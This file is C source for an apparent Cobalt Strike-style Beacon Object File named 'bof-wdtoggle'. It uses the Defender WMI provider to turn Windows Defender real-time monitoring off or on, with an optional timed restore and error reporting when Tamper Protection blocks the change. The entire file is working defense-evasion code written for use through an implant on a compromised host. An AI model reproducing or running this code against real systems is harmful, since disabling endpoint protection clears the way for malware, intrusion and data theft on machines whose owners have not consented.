/*
 * bof-wdtoggle <off|on> [seconds]
 *
 * Toggle Defender real-time monitoring through the Defender WMI provider:
 *   ROOT\Microsoft\Windows\Defender  MSFT_MpPreference::Set
 *
 * Tamper Protection blocks this on current Windows builds; the BOF reports
 * the exact WMI error instead of silently changing a policy registry value.
 * `seconds` optionally re-enables protection after a delay (off mode only).
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

#ifndef RPC_C_AUTHN_WINNT
#define RPC_C_AUTHN_WINNT 10
#endif
#ifndef RPC_C_AUTHZ_NONE
#define RPC_C_AUTHZ_NONE 0
#endif
#ifndef RPC_C_AUTHN_LEVEL_CALL
#define RPC_C_AUTHN_LEVEL_CALL 3
#endif
#ifndef RPC_C_IMP_LEVEL_IMPERSONATE
#define RPC_C_IMP_LEVEL_IMPERSONATE 3
#endif
#ifndef EOAC_NONE
#define EOAC_NONE 0
#endif

static const GUID wdt_clsid_wbemlocator =
    {0x4590f811, 0x1d3a, 0x11d0, {0x89, 0x1f, 0x00, 0xaa, 0x00, 0x4b, 0x2e, 0x24}};
static const GUID wdt_iid_iwbemlocator =
    {0xdc12a687, 0x737f, 0x11cf, {0x88, 0x4d, 0x00, 0xaa, 0x00, 0x4b, 0x2e, 0x24}};

static HRESULT set_realtime(IWbemServices *svc, int enabled)
{
    IWbemClassObject *cls = NULL, *in_sig = NULL, *in_inst = NULL;
    IWbemClassObject *out = NULL;
    VARIANT v;
    HRESULT hr;

    hr = svc->lpVtbl->GetObject(svc, L"MSFT_MpPreference", 0, NULL, &cls, NULL);
    if (FAILED(hr) || !cls) return hr;

    hr = cls->lpVtbl->GetMethod(cls, L"Set", 0, &in_sig, NULL);
    if (FAILED(hr) || !in_sig) goto done;

    hr = in_sig->lpVtbl->SpawnInstance(in_sig, 0, &in_inst);
    if (FAILED(hr) || !in_inst) goto done;

    OLEAUT32$VariantInit(&v);
    v.vt = VT_BOOL;
    v.boolVal = enabled ? VARIANT_TRUE : VARIANT_FALSE;
    hr = in_inst->lpVtbl->Put(in_inst, L"DisableRealtimeMonitoring", 0, &v, 0);
    OLEAUT32$VariantClear(&v);
    if (FAILED(hr)) goto done;

    hr = svc->lpVtbl->ExecMethod(svc, L"MSFT_MpPreference=@", L"Set", 0, NULL,
                                 in_inst, &out, NULL);
    if (SUCCEEDED(hr) && out) {
        VARIANT rv;
        OLEAUT32$VariantInit(&rv);
        if (SUCCEEDED(out->lpVtbl->Get(out, L"ReturnValue", 0, &rv, NULL, NULL))) {
            if (rv.vt == VT_I4 && rv.lVal != 0)
                hr = (HRESULT)0x80004005L;
            OLEAUT32$VariantClear(&rv);
        }
    }

done:
    if (out) out->lpVtbl->Release(out);
    if (in_inst) in_inst->lpVtbl->Release(in_inst);
    if (in_sig) in_sig->lpVtbl->Release(in_sig);
    if (cls) cls->lpVtbl->Release(cls);
    return hr;
}

void go(char *args, int alen)
{
    datap parser;
    char *mode = "", *sp = "";
    int mlen = 0, slen = 0;
    int enabled, seconds = 0;
    IWbemLocator *loc = NULL;
    IWbemServices *svc = NULL;
    BSTR ns = NULL, cls = NULL;
    HRESULT hr;
    int coinit = 0;

    BeaconDataParse(&parser, args, alen);
    mode = BeaconDataExtract(&parser, &mlen);
    sp = BeaconDataExtract(&parser, &slen);
    if (sp && sp[0]) seconds = bof_atoi(sp);
    if (seconds < 0 || seconds > 3600) seconds = 0;

    if (!mode || (bof_stricmp(mode, "off") != 0 &&
                  bof_stricmp(mode, "on") != 0)) {
        BeaconPrintf(CALLBACK_ERROR, "usage: wdtoggle <off|on> [seconds]\n");
        return;
    }
    enabled = (bof_stricmp(mode, "on") == 0);

    BeaconPrintf(CALLBACK_OUTPUT,
                 "================ Defender real-time toggle ================\n");

    hr = OLE32$CoInitializeEx(NULL, COINIT_APARTMENTTHREADED);
    if (SUCCEEDED(hr)) coinit = 1;
    else if (hr != (HRESULT)0x80010106L) {
        bof_error_hresult("CoInitializeEx", hr, "COM is unavailable");
        return;
    }

    hr = OLE32$CoCreateInstance(&wdt_clsid_wbemlocator, NULL,
            CLSCTX_INPROC_SERVER, &wdt_iid_iwbemlocator, (void **)&loc);
    if (FAILED(hr) || !loc) {
        bof_error_hresult("CoCreateInstance(WbemLocator)", hr,
                          "the WMI service is unavailable");
        goto cleanup;
    }

    ns = OLEAUT32$SysAllocString(L"ROOT\\Microsoft\\Windows\\Defender");
    if (!ns) goto cleanup;
    hr = loc->lpVtbl->ConnectServer(loc, ns, NULL, NULL, NULL, 0, NULL, NULL, &svc);
    if (FAILED(hr) || !svc) {
        bof_error_hresult("ConnectServer(Defender)", hr,
                          "requires the Defender WMI provider and admin rights");
        goto cleanup;
    }
    OLE32$CoSetProxyBlanket((IUnknown *)svc, RPC_C_AUTHN_WINNT,
                            RPC_C_AUTHZ_NONE, NULL, RPC_C_AUTHN_LEVEL_CALL,
                            RPC_C_IMP_LEVEL_IMPERSONATE, NULL, EOAC_NONE);

    hr = set_realtime(svc, enabled);
    if (SUCCEEDED(hr)) {
        BeaconPrintf(CALLBACK_OUTPUT, "[+] requested real-time monitoring %s\n",
                     enabled ? "ON" : "OFF");
        if (!enabled)
            BeaconPrintf(CALLBACK_OUTPUT,
                         "[*] verify with bof-wdstatus; Tamper Protection may override\n");
    } else {
        bof_error_hresult("MSFT_MpPreference::Set", hr,
                          "Tamper Protection or policy enforcement is likely active");
    }

    if (!enabled && seconds > 0 && SUCCEEDED(hr)) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] sleeping %d second(s), then restoring protection\n", seconds);
        KERNEL32$Sleep((DWORD)seconds * 1000);
        hr = set_realtime(svc, 1);
        if (SUCCEEDED(hr))
            BeaconPrintf(CALLBACK_OUTPUT, "[+] real-time monitoring restored\n");
        else
            bof_error_hresult("MSFT_MpPreference::Set(restore)", hr,
                              "protection may still be off; re-enable manually");
    }

cleanup:
    if (svc) svc->lpVtbl->Release(svc);
    if (loc) loc->lpVtbl->Release(loc);
    if (ns) OLEAUT32$SysFreeString(ns);
    (void)cls;
    if (coinit) OLE32$CoUninitialize();
}
